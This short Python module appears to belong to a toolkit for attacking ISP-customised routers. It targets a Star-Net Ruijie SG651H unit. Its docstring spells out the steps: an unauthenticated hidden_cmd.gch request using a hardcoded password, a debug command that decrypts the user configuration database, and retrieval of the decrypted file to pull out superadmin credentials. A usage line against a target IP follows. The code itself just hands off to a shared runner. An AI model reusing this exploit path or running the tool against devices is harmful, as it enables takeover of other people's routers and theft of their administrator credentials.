#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""星网锐捷 SG651H（中国联通成都定制，XGPON/4+1）—— issue #87

家族：联通 .gch 框架（免登录 hidden_cmd.gch）
默认端口：80
已验证的路径：GET/POST /hidden_cmd.gch?pwd=aDm8H%25MdA
  → sidbg 1 DB decry /userconfig/cfg/db_user_cfg.xml
  → 分片取回 /tmp/debug-decry-cfg → 解析 DevAuthInfo（超管账号/口令）
用法：python3 models/sg651h.py -H 192.168.1.1
"""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from models._base import run

if __name__ == "__main__":
    sys.exit(run("cu", 80))
